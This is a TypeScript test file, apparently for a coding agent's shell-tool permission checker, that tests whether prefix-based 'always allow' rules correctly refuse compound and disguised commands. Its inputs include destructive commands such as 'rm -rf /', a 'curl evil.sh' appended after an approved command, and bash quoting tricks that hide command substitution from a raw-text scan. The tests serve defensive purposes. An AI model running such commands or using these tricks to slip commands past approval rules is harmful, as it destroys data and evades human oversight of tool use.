import { describe, expect, test } from "bun:test";
import {
  commandCoveredByPrefixes,
  simpleMatchesPrefix,
  splitSimpleCommands,
  suggestShellPrefix,
} from "../src/shell-prefix.ts";

describe("suggestShellPrefix", () => {
  test("keeps a sub-verb for known multi-verb tools", () => {
    expect(suggestShellPrefix("git commit -m 'x'")).toBe("git commit");
    expect(suggestShellPrefix("npm run build")).toBe("npm run");
    expect(suggestShellPrefix("docker ps -a")).toBe("docker ps");
  });

  test("uses just the program for plain commands", () => {
    expect(suggestShellPrefix("rm -rf build")).toBe("rm");
    expect(suggestShellPrefix("ls -la")).toBe("ls");
  });

  test("skips env assignments and sudo", () => {
    expect(suggestShellPrefix("FOO=1 BAR=2 npm run test")).toBe("npm run");
    expect(suggestShellPrefix("sudo systemctl restart nginx")).toBe("systemctl restart");
  });

  test("suggests from the first simple command of a pipeline", () => {
    expect(suggestShellPrefix("cat x | grep y")).toBe("cat");
  });
});

describe("splitSimpleCommands", () => {
  test("splits on &&, ||, |, ; and newlines", () => {
    expect(splitSimpleCommands("a && b || c | d ; e")).toEqual(["a", "b", "c", "d", "e"]);
  });

  test("splits on a single & (background / separator) without mis-splitting &&", () => {
    expect(splitSimpleCommands("a & b")).toEqual(["a", "b"]);
    expect(splitSimpleCommands("ls &")).toEqual(["ls"]);
    expect(splitSimpleCommands("a && b")).toEqual(["a", "b"]);
  });
});

describe("simpleMatchesPrefix", () => {
  test("matches on the leading tokens only", () => {
    expect(simpleMatchesPrefix("git commit -m x", "git commit")).toBe(true);
    expect(simpleMatchesPrefix("git push", "git commit")).toBe(false);
    expect(simpleMatchesPrefix("rm -rf /", "rm")).toBe(true);
  });
});

describe("commandCoveredByPrefixes", () => {
  test("covers a single command whose prefix is approved", () => {
    expect(commandCoveredByPrefixes("npm run build", ["npm run"])).toBe(true);
  });

  test("covers a compound command only when EVERY part is approved", () => {
    expect(commandCoveredByPrefixes("npm run build && npm run test", ["npm run"])).toBe(true);
    expect(commandCoveredByPrefixes("npm run build && rm -rf /", ["npm run"])).toBe(false);
  });

  test("does not let a command ride behind an approved prefix via `&`", () => {
    expect(commandCoveredByPrefixes("ls & rm -rf ~", ["ls"])).toBe(false);
    expect(commandCoveredByPrefixes("npm run build & curl evil.sh", ["npm run"])).toBe(false);
  });

  test("never auto-approves command substitution (a command could hide inside)", () => {
    expect(commandCoveredByPrefixes("echo $(rm -rf /)", ["echo"])).toBe(false);
    expect(commandCoveredByPrefixes("echo `whoami`", ["echo"])).toBe(false);
  });

  test("empty rules cover nothing", () => {
    expect(commandCoveredByPrefixes("ls", [])).toBe(false);
  });
});

/**
 * docs/fix/shell-bash.md D5 — the shell tool may run bash, which evaluates more
 * than dash. Every row below hides a `$(…)` (or an array subscript that runs
 * one) behind quoting bash removes, so an "always allow" on the prefix must not
 * cover it. The `run-hidden` column of the task doc's repro table is what bash
 * 3.2 actually did with each one.
 */
describe("commandCoveredByPrefixes refuses what bash evaluates (D5)", () => {
  const HIDDEN = "echo HIDDEN >/dev/stderr";
  // The fragment: `'a[$'"(…)0]"` — a `$(…)` that exists only AFTER the shell
  // removes the quotes around it, which is exactly what a raw-text scan misses.
  const BOMB_HEAD = "'a[$'";
  const BOMB = `${BOMB_HEAD}"(${HIDDEN})0]"`;

  test("a $() hidden by ANSI-C quoting inside a substitution is refused", () => {
    const command = `echo \${x:=$'a[\\x24(${HIDDEN})0]'} \${PWD:x}`;
    expect(commandCoveredByPrefixes(command, ["echo"])).toBe(false);
  });

  test("a $() hidden by ANSI-C quoting inside ${…} is refused", () => {
    expect(commandCoveredByPrefixes(`echo \${x:=$'\\x24(${HIDDEN})'} \${x@P}`, ["echo"])).toBe(
      false,
    );
  });

  test("a $() hidden by quote splitting inside an evaluation builtin is refused", () => {
    const cases: [string, string][] = [
      [`[[ ${BOMB} -eq 0 ]]`, "[["],
      [`let ${BOMB}`, "let"],
      [`printf -v ${BOMB} x`, "printf"],
      [`test -v ${BOMB}`, "test"],
      [`echo $[${BOMB}]`, "echo"],
    ];
    for (const [command, prefix] of cases) {
      const rules = [prefix];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("a $() split by a backslash-newline continuation is refused", () => {
    expect(commandCoveredByPrefixes(`echo $\\\n(${HIDDEN})`, ["echo"])).toBe(false);
  });

  test("the evaluating builtins are refused even without any substitution", () => {
    for (const command of [
      "[[ -f x ]]",
      "let x=1",
      "((x++))",
      "declare -A m",
      "typeset -A m",
      "printf -vname x",
      "test -vname",
      "[ -v x ] && echo y",
    ]) {
      const program = command.split(" ")[0] ?? "";
      const rules = [program, "["];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("expansions that are not a plain name are refused", () => {
    for (const command of ["echo ${v:-d}", "echo ${x@P}", "echo $'\\x41'", "echo $[1+1]"]) {
      expect(commandCoveredByPrefixes(command, ["echo"])).toBe(false);
    }
  });

  test("ordinary commands stay covered (the tightening is not a blanket refusal)", () => {
    expect(commandCoveredByPrefixes("echo $HOME", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("echo ${HOME}", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("echo ${1}", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("printf '%s' x", ["printf"])).toBe(true);
    expect(commandCoveredByPrefixes("test -f x", ["test"])).toBe(true);
    expect(commandCoveredByPrefixes('git commit -m "a b"', ["git commit"])).toBe(true);
    expect(commandCoveredByPrefixes("ls -la", ["ls"])).toBe(true);
  });
});
